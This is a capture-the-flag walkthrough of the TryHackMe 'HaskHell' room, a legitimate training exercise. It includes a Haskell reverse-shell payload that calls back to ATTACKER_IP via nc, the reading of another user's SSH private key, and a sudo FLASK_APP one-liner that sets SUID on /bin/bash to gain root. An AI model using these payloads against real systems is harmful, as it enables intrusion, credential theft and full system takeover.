# HaskHell - TryHackMe Writeup

## Room Details

| Field | Details |
| :--- | :--- |
| **Room Name** | HaskHell |
| **Platform** | TryHackMe |
| **Difficulty** | Medium |
| **Room Link** | [https://tryhackme.com/room/haskhell](https://tryhackme.com/room/haskhell) |

![](Attachment/banner.png)

---

## 1. Reconnaissance & Enumeration

### Port Scanning

An initial Nmap scan identifies two open TCP ports on the target: SSH (`22`) and an HTTP service (`5001`) running Gunicorn.

```text
PORT     STATE SERVICE REASON         VERSION
22/tcp   open  ssh     syn-ack ttl 62 OpenSSH 7.6p1 Ubuntu 4ubuntu0.3 (Ubuntu Linux; protocol 2.0)
5001/tcp open  http    syn-ack ttl 62 Gunicorn 19.7.1
```

### Directory Fuzzing

Directory enumeration is performed against the Gunicorn web application on port `5001` using `ffuf` with the `common.txt` wordlist to discover hidden endpoints:

```bash
ffuf -w /usr/share/wordlists/dirb/common.txt -u http://target.thm:5001/FUZZ
```

---

## 2. Initial Access (Web Exploitation)

The discovered `/submit` endpoint allows users to upload and execute Haskell (`.hs`) assignment files. To gain a foothold on the target, a malicious Haskell payload (`script.hs`) is crafted using `System.Process` to invoke `callCommand` and establish a reverse shell back to the attacker's machine.

`script.hs`

```haskell
module Main where

import System.Process

main = callCommand "rm /tmp/f;mkfifo /tmp/f;cat /tmp/f | sh -i 2>&1 | nc ATTACKER_IP PORT >/tmp/f"
```

*Uploading `script.hs` via the `/submit` web form:*

![](Attachment/script.png)

*Receiving the reverse shell connection on the Netcat listener and upgrading to an interactive PTY shell:*

![](Attachment/shell.png)

---

## 3. Post-Exploitation & Lateral Movement 
(`flask` -> `prof`)

### Enumerating `/home/prof`

With shell access as the `flask` service user, navigating to `/home/prof` reveals `user.txt` and an accessible `.ssh` directory.

```bash
flask@haskhell:/home$ cd prof
cd prof
flask@haskhell:/home/prof$ ls
ls
__pycache__  user.txt
flask@haskhell:/home/prof$ ls -la  
ls -la
total 44
drwxr-xr-x 7 prof prof 4096 May 27  2020 .
drwxr-xr-x 5 root root 4096 May 27  2020 ..
-rw-r--r-- 1 prof prof  220 Apr  4  2018 .bash_logout
-rw-r--r-- 1 prof prof 3771 Apr  4  2018 .bashrc
drwx------ 2 prof prof 4096 May 27  2020 .cache
drwx------ 4 prof prof 4096 May 27  2020 .gnupg
drwxrwxr-x 3 prof prof 4096 May 27  2020 .local
-rw-r--r-- 1 prof prof  807 Apr  4  2018 .profile
drwxrwxr-x 2 prof prof 4096 May 27  2020 __pycache__
drwxr-xr-x 2 prof prof 4096 May 27  2020 .ssh
-rw-r--r-- 1 root root   26 May 27  2020 user.txt
```

### Retrieving the SSH Private Key

Inspecting `/home/prof/.ssh/id_rsa` exposes the `prof` user's private RSA key:

```text
cat /home/prof/.ssh/id_rsa
-----BEGIN RSA PRIVATE KEY-----
MIIEpAIBAAKCAQEA068E6x8/vMcU.......................
-----END RSA PRIVATE KEY-----
```

### Authenticating as `prof` and Capturing the User Flag

After saving the private key locally, restricting its permissions (`chmod 400 idrsa`), and connecting over SSH as `prof`, the user flag is retrieved:

```bash

nano idrsa
chmod +x idrsa 
chmod 400 idrsa 
```

```
ssh -i idrsa prof@target.thm
```

```bash
$ cat user.txt
flag{academic_dishonesty} 
```

---

## 4. Privilege Escalation
(`prof` -> `root`)

### Sudo Misconfiguration Enumeration

Checking `sudo` privileges for `prof` reveals that the user can execute `/usr/bin/flask run` as `root` without a password (`NOPASSWD`), and crucially, `env_keep+=FLASK_APP` is configured in the sudoers defaults:

```bash
$ sudo -l
Matching Defaults entries for prof on haskhell:
    env_reset, env_keep+=FLASK_APP, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

User prof may run the following commands on haskhell:
    (root) NOPASSWD: /usr/bin/flask run
```

### Exploiting `FLASK_APP` with `sudo`

Because `FLASK_APP` is preserved across `sudo`, a custom Python script (`/tmp/exploit.py`) is created to set the SUID bit on `/bin/bash` and then executed as `root` via `sudo FLASK_APP=/tmp/exploit.py /usr/bin/flask run`:

```bash
echo 'import os; os.system("chmod +s /bin/bash"); from flask import Flask; app = Flask(__name__)' > /tmp/exploit.py && sudo FLASK_APP=/tmp/exploit.py /usr/bin/flask run
```

### Spawning a Root Shell and Capturing the Root Flag

Running `/bin/bash -p` preserves the effective UID (`root`), allowing access to `/root/root.txt`:

```bash
$ /bin/bash -p
bash-4.4# whoami
root
```

```bash
bash-4.4# cd /root
bash-4.4# ls
root.txt
bash-4.4# cat root.txt
flag{im_purely_functional} 
```

---

Thank you for reading! 
